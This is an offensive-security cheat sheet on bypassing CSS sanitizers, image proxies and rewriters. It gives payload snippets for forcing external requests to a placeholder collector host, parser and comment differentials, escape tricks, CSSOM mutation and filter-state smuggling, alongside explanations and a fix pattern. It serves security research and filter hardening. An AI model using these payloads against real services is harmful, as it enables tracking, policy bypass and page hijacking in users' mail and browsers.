# Getting CSS past a filter, proxy, or rewriter

When a sanitizer strips, prefixes, or proxies your CSS, these are the
discrepancies worth probing. Methodology first: send a probe, inspect the
*transformed output* in devtools, record input → output verbatim, then mutate
against what you observed. Kept notes are what make chaining possible.

## Every way to make an external request

Useful when a filter blocks `url()` or `@import` specifically:

```html
<div style="background:-webkit-image-set('/foo')">
<div style="background:image-set('/foo')">
<div style="background:image-set(url('/foo'))">
<div style="background:url('/foo')">
<style>@import url(/foo)</style>
<style>@import "/foo";</style>
<style>@import '/foo';</style>
<style>@import /foo ;</style>
<style> /*# sourceMappingURL=https://COLLECTOR */ </style>
<style> /*@ sourceMappingURL=https://COLLECTOR */ </style>   <!-- legacy -->
```

Many properties other than `background` fetch, including
`-webkit-mask-box-image`. When a blocklist names properties, enumerate
fetching properties rather than fighting the named one. PortSwigger's Shazzer
collections hold the fuzzed sets (property names, fetching properties, escapes).

## Syntax the parser accepts and a filter may not

Missing closing parentheses, adjacent tokens with no separator, and NUL escapes
all parse:

```html
<style>div{background:0%url(/foo)}</style>
<style>div{background:calc(99% + 1%)url(/foo);}</style>
<div id=x style="color:var(--&#0,red">test</div>
<div id=x style="--&#0:red;color:var(--&#0">test</div>
```

Firefox ignores curly braces before a property name, which defeats a
property-name deny list: `<div style="}color:red">test</div>`.

## What counts as a comment

Sanitizers routinely disagree with the parser here:

```html
<div style="/*Is a Comment*/">
<div style="background:url(/*Not a Comment*/)">
<div style="background:url('foo'/* Is a Comment*/)">
<div style="background:url(aa/*Not a comment);">
<div style="background:url('foo /*Is a Comment*/ bar')">
<div style="background:url(a a/*Not a comment)">
```

## Escapes make an absolute URL look relative

CSS allows hex escapes between slashes, so a filter that only checks for a
scheme or `//` sees a relative path while the browser resolves a host:

```css
background: url(/\0a/COLLECTOR)
background: url(/\D/COLLECTOR)
content: url(/\5c/COLLECTOR/path)
```

This is the shape of a real image-proxy bypass: the sanitizer rewrites what it
believes is a relative URL, the browser fetches an attacker host. Pair it with a
host the CSP already allowlists and you have a request the policy permits.

## Image proxies

A webmail image proxy base64s the URL into its own path
(`background:url(//evil)` → `url(https://cdn/proxy/aHR0cHM6Ly9ldmls/)`),
which both gates the request and hides the viewer's IP. Bypasses seen in
practice: the escaped-backslash trick above; a pile of nested `Url(` tokens that
desynchronises the rewriter's own prefixing; and `image-set(var(--x,'//evil'))`,
where the sanitizer empties the literal string it can see but never evaluates
the fallback inside `var()`.

## CSSOM mutation

A filter that parses with the CSSOM and re-serialises what the browser
*understood* can be fed safe-looking CSS that decodes into malicious CSS on
read-back, because Chrome resolves escapes when serialising. Keyframe names and
media queries are both carriers:

```css
/* input */  @keyframes \7b\7d\7d\2a\7b\63\6f\6c\6f\72\3a\72\65\64\7d { from { color:red } }
/* output */ @keyframes {}}*{color:red} { from { color:red } }

/* input */  @media s\63\72\65\65\6e\7d\2a\7b\63\6f\6c\6f\72\3a\72\65\64\7d print { body { color:red } }
/* output */ @media screen } * {color:red} print { … }
```

Either escapes the per-message prefix a client adds to selectors, which is what
confines untrusted CSS to the message body. These mutations still work in
Chrome; any CSSOM-based CSS filter is a candidate. The fix pattern — and so the
thing to check for — is a strict character allowlist on names and media text
(`/[^A-Za-z0-9:,.()_\-\/]/` → skip).

## Smuggling past a stateful filter

Outlook's sanitizer was broken by convincing it that a later construct was
still part of an `@media` query, then that arbitrary CSS was inside a string:

```css
@media --narrow-window;@import'//host';        /* import allowed, CSP blocked it */
@media --narrow-window;*{color:red};           /* arbitrary selector */
@media --narrow-window;/*"*/.xyz{position:fixed};  /* arbitrary CSS */
```

The last one is the general lesson: a comment containing an unbalanced quote can
leave a hand-written filter in a "dangling string" state where it stops
inspecting. When a filter keeps an allowlist, look for the state machine that
decides *where* the allowlist applies rather than attacking the list itself.

## CSS gadgets

A **CSS gadget** is existing first-party JavaScript that appends an element
carrying a CSS property or value the sanitizer's allowlist would have rejected —
`position: fixed`, for instance. The sanitizer never sees it, so a surface that
allow-lists custom `data-*` attributes consumed by its own DOM-manipulating
library hands you properties off the list. `!important` then overrides the
library's own attempts to pin `visibility` and friends, because those properties
*are* on the allowlist.

Hunting one: allow-listed custom attributes are the tell. Put them in your
payload, watch what the app's own code does with the sanitized DOM, and diff
the resulting computed styles against the documented allowlist.
